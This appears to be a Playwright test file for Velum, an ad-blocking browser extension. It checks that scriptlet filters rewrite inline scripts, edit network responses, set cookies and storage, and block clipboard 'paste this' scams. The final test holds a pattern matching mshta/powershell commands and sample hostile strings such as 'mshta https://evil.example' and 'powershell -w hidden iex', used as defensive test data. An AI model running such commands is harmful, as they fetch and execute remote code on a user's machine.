// What scriptlet filters do in a real page: uBlock Origin calls that
// `src/engine/scriptlet-calls.ts` rewrites for the bundled scriptlets, and Velum's
// own scriptlets. The generated code runs from a throwaway extension, at the same
// moment and in the same world as Velum runs it, with nothing else on the page.
import { mkdtemp, rm, writeFile } from 'node:fs/promises';
import { createServer, type Server } from 'node:http';
import type { AddressInfo } from 'node:net';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { chromium, expect, test, type BrowserContext, type Page } from '@playwright/test';
import { collectScriptlet, emitScriptletFiles, emptyScriptletSet } from '../../scripts/lib/scriptlets';

let server: Server;
let origin: string;
let html = '';
let headers: Record<string, string> = {};
let context: BrowserContext | undefined;
let extension = '';

const PLAYER = JSON.stringify({ adPlacements: [1], adSlots: [2], video: 'v', mode: '1', nested: { ads: { id: 7 } } });

test.beforeAll(async () => {
  server = createServer((req, res) => {
    if (/^\/(?:player|other)/.test(req.url!)) return void res.writeHead(200, { 'content-type': 'application/json' }).end(PLAYER);
    // The favicon, among others, must not bring the page's headers (and cookies) back.
    if (req.url !== '/page') return void res.writeHead(404).end();
    res.writeHead(200, { 'content-type': 'text/html', ...headers }).end(`<!doctype html><html><body>${html}</body></html>`);
  });
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
  origin = `http://site.localhost:${(server.address() as AddressInfo).port}`;
});
test.afterAll(() => new Promise<void>((resolve) => server.close(() => resolve())));
test.afterEach(async () => {
  await context?.close();
  if (extension) await rm(extension, { recursive: true, force: true });
  context = undefined;
  extension = '';
});

/** Opens a page with these scriptlet filters applied, as a trusted list's. */
async function open(filters: string[], body = '', extraHeaders: Record<string, string> = {}): Promise<Page> {
  const set = emptyScriptletSet();
  for (const f of filters) collectScriptlet(set, 'site.localhost', '##', `+js(${f})`, true);
  expect(set.skipped).toEqual({ unsupported: 0, untrusted: 0, invalid: 0 });
  const { files } = emitScriptletFiles('ads-test', set, new Map());
  extension = await mkdtemp(path.join(tmpdir(), 'velum-scriptlets-'));
  await Promise.all(files.map((f, i) => writeFile(path.join(extension, `${i}.js`), f.code)));
  const manifest = {
    manifest_version: 3,
    name: 'Scriptlet calls',
    version: '1',
    content_scripts: [{ matches: ['http://*/*'], js: files.map((_, i) => `${i}.js`), run_at: 'document_start', world: 'MAIN' }],
  };
  await writeFile(path.join(extension, 'manifest.json'), JSON.stringify(manifest));
  context = await chromium.launchPersistentContext('', {
    channel: 'chromium',
    headless: true,
    args: [`--disable-extensions-except=${extension}`, `--load-extension=${extension}`],
  });
  html = body;
  headers = extraHeaders;
  const page = await context.newPage();
  await page.goto(`${origin}/page`);
  return page;
}

const getJson = (page: Page, url: string) => page.evaluate((u) => fetch(u).then((r) => r.json()), url);

/** One XMLHttpRequest, read the way pages do; `null` when it never finishes. */
const xhr = (page: Page, url: string, type: XMLHttpRequestResponseType = '') =>
  page.evaluate(
    ([u, t]) =>
      new Promise<{ status: number; response: unknown; text: string | null; type: string | null } | null>((resolve) => {
        const x = new XMLHttpRequest();
        x.open('GET', u!);
        x.responseType = t as XMLHttpRequestResponseType;
        x.onload = () =>
          resolve({
            status: x.status,
            response: x.response,
            text: t ? null : x.responseText,
            type: x.getResponseHeader('content-type'),
          });
        x.send();
        setTimeout(() => resolve(null), 3000);
      }),
    [url, type],
  );

test('changes the text of inline scripts before they run', async () => {
  const page = await open(
    [
      'rpnt, script, "adsEnabled = true", "adsEnabled = false", condition, player',
      'rpnt, script, /count = \\d+/, count = 0, sedCount, 1',
      'rmnt, script, showWall, excludes, keepMe',
    ],
    `<script>window.adsEnabled = true; /* player */</script>
     <script>window.otherAds = 1; adsEnabled2 = true;</script>
     <script>window.count = 5</script>
     <script>window.second = 1; window.count2 = 1; count = 9</script>
     <script>window.wall = 'showWall'</script>
     <script>window.kept = 'showWall keepMe'</script>`,
  );
  expect(
    await page.evaluate(() => {
      const w = window as unknown as Record<string, unknown>;
      return [w.adsEnabled, w.adsEnabled2, w.count, w.wall, w.kept];
    }),
  ).toEqual([false, true, 9, undefined, 'showWall keepMe']);
});

test('changes inline scripts on pages that enforce Trusted Types', async () => {
  const page = await open(['rpnt, script, wall = 1, wall = 0'], '<script>window.wall = 1</script>', {
    'content-security-policy': "require-trusted-types-for 'script'",
  });
  expect(await page.evaluate(() => (window as unknown as { wall: number }).wall)).toBe(0);
});

test('stops watching once the page has loaded, unless told to stay', async () => {
  const page = await open(['rpnt, p, late ad, gone, stay, 1', 'rpnt, b, late ad, gone'], '<p>late ad</p><b>late ad</b>');
  const texts = () => page.evaluate(() => [...document.querySelectorAll('p, b')].map((el) => el.textContent));
  expect(await texts()).toEqual(['gone', 'gone']);
  await page.evaluate(() => document.body.insertAdjacentHTML('beforeend', '<p>late ad</p><b>late ad</b>'));
  expect(await texts()).toEqual(['gone', 'gone', 'gone', 'late ad']);
});

test('edits answers to fetch, only for the named address', async () => {
  const page = await open([
    `trusted-rpfr, '"adPlacements"', '"no_ads"', player?`,
    'json-prune-fetch-response, nested.ads, , propsToMatch, /player',
    'trusted-json-edit-fetch-response, .mode="0", propsToMatch, /player',
  ]);
  const player = await getJson(page, '/player?id=1');
  expect(player).toEqual({ no_ads: [1], adSlots: [2], video: 'v', mode: '0', nested: {} });
  expect(await getJson(page, '/other')).toEqual(JSON.parse(PLAYER));
});

test('edits answers to XMLHttpRequest and leaves other response types alone', async () => {
  const page = await open([`trusted-replace-xhr-response, '"adPlacements"', '"no_ads"', /\\/player/`]);
  const text = await xhr(page, '/player?id=1');
  expect(text).toMatchObject({ status: 200, type: 'application/json' });
  expect(text!.text).toBe(PLAYER.replace('adPlacements', 'no_ads'));
  expect(text!.response).toBe(text!.text);
  // The page asked for an object: it must still get one.
  expect((await xhr(page, '/player?id=1', 'json'))?.response).toEqual(JSON.parse(PLAYER));
  expect((await xhr(page, '/other'))?.text).toBe(PLAYER);
});

test('prunes JSON answers to XMLHttpRequest for the named address', async () => {
  const page = await open(['json-prune-xhr-response, nested.ads adSlots, , propsToMatch, /player']);
  expect(JSON.parse((await xhr(page, '/player'))!.text!)).toEqual({ adPlacements: [1], video: 'v', mode: '1', nested: {} });
  expect((await xhr(page, '/player', 'json'))?.response).toEqual({ adPlacements: [1], video: 'v', mode: '1', nested: {} });
  expect((await xhr(page, '/other'))?.text).toBe(PLAYER);
});

test('sets values, storage and cookies as trusted filters ask', async () => {
  const page = await open([
    'trusted-set, velumText, json:"visible"',
    'trusted-set, velumObject, json:{"ads":[1]}',
    'trusted-set, velumFunction, noopFunc',
    'trusted-json-edit, ..showAds=false',
    'trusted-set-local-storage-item, closed, $now$',
    'trusted-set-cookie, seen, yes',
    'trusted-set-attr, #slot, data-status, filled',
  ], '<div id="slot"></div>');
  await expect(page.locator('#slot')).toHaveAttribute('data-status', 'filled');
  const got = await page.evaluate(() => {
    const w = window as unknown as Record<string, unknown>;
    return {
      text: w.velumText,
      object: w.velumObject,
      fn: typeof w.velumFunction,
      json: JSON.parse('{"a":{"showAds":true}}') as unknown,
      closed: Number(localStorage.getItem('closed')) > 1e12,
      cookie: document.cookie,
    };
  });
  expect(got).toEqual({
    text: 'visible',
    object: { ads: [1] },
    fn: 'function',
    json: { a: { showAds: false } },
    closed: true,
    cookie: 'seen=yes',
  });
});

test('deletes a cookie a trusted filter expires at once', async () => {
  const page = await open(['trusted-set-cookie, _track.id, , 0'], '', { 'set-cookie': '_track.id=1; path=/' });
  expect(await page.evaluate(() => document.cookie)).toBe('');
});

test('changes arguments and stops calls', async () => {
  const page = await open([
    'trusted-replace-argument, document.getElementById, 0, json:"real", condition, /^bait$/',
    'trusted-replace-argument, eval, 0, repl:/ads=true/ads=false/',
    `trusted-suppress-native-method, Storage.prototype.setItem, '"adCount"'`,
    'trusted-replace-outbound-text, atob, secret, public',
    'trusted-prevent-xhr, adsbygoogle, loaded',
  ], '<div id="real"></div><div id="bait"></div>');
  const got = await page.evaluate(() => {
    localStorage.setItem('adCount', '1');
    localStorage.setItem('theme', 'dark');
    return {
      element: document.getElementById('bait')!.id,
      // eslint-disable-next-line no-eval
      evaluated: (0, eval)('var ads=true; ads') as boolean,
      stored: [localStorage.getItem('adCount'), localStorage.getItem('theme')],
      decoded: atob(btoa('a secret')),
    };
  });
  expect(got).toEqual({ element: 'real', evaluated: false, stored: [null, 'dark'], decoded: 'a public' });
  expect((await xhr(page, '/adsbygoogle.js'))?.text).toBe('loaded');
});

test('keeps AdGuard’s own arguments in uBlock Origin syntax', async () => {
  const page = await open(
    ['set-cookie, asked, 1, /, site.localhost', 'remove-node-text, #text, ad text, .box', 'set, velumRandom, 1, as, function'],
    '<p class="box">ad text</p><p>ad text</p>',
  );
  await expect(page.locator('p').first()).toHaveText('');
  await expect(page.locator('p').nth(1)).toHaveText('ad text');
  expect(await page.evaluate(() => (window as unknown as { velumRandom: () => number }).velumRandom())).toBe(1);
});

test('clicks a button', async () => {
  const page = await open(['trusted-click-element, #next'], '<button id="next" onclick="this.textContent = \'clicked\'">Next</button>');
  await expect(page.locator('#next')).toHaveText('clicked');
});

test('keeps commands of “paste this” scams out of the clipboard and says so', async () => {
  const page = await open(
    ['prevent-clipboard-write, /^(mshta|powershell) /mi, domAlert, Beware, excludeMatches, /Maintainer/'],
    '<textarea id="field">mshta https://evil.example</textarea><p id="text">Plain text</p>',
    { 'content-security-policy': "require-trusted-types-for 'script'; style-src 'none'" },
  );
  await context!.grantPermissions(['clipboard-read', 'clipboard-write'], { origin });
  const clipboard = () => page.evaluate(() => navigator.clipboard.readText());
  const notice = page.locator('velum-notice');

  await page.evaluate(() => navigator.clipboard.writeText('npm install velum'));
  expect(await clipboard()).toBe('npm install velum');
  await expect(notice).toHaveCount(0);

  // Every way a page can write.
  await page.evaluate(() => navigator.clipboard.writeText('  powershell -w hidden iex'));
  await expect(notice).toBeVisible();
  await page.evaluate(() =>
    navigator.clipboard.write([new ClipboardItem({ 'text/plain': new Blob(['mshta https://evil.example'], { type: 'text/plain' }) })]),
  );
  await page.evaluate(() => {
    document.querySelector('textarea')!.select();
    document.execCommand('copy');
  });
  await page.evaluate(() => {
    getSelection()!.selectAllChildren(document.getElementById('text')!);
    document.addEventListener('copy', (e) => {
      e.preventDefault();
      e.clipboardData!.setData('text/plain', 'mshta https://evil.example');
    }, { once: true });
    document.execCommand('copy');
  });
  expect(await clipboard()).not.toContain('evil');
  // One notice at a time, styled in spite of the page's CSP.
  await expect(notice).toHaveCount(1);
  expect((await notice.boundingBox())!.width).toBeGreaterThan(200);

  await page.evaluate(() => navigator.clipboard.writeText('powershell # Maintainer notes'));
  expect(await clipboard()).toBe('powershell # Maintainer notes');
  await page.evaluate(() =>
    navigator.clipboard.write([new ClipboardItem({ 'text/plain': Promise.resolve(new Blob(['fine'], { type: 'text/plain' })) })]),
  );
  expect(await clipboard()).toBe('fine');
});
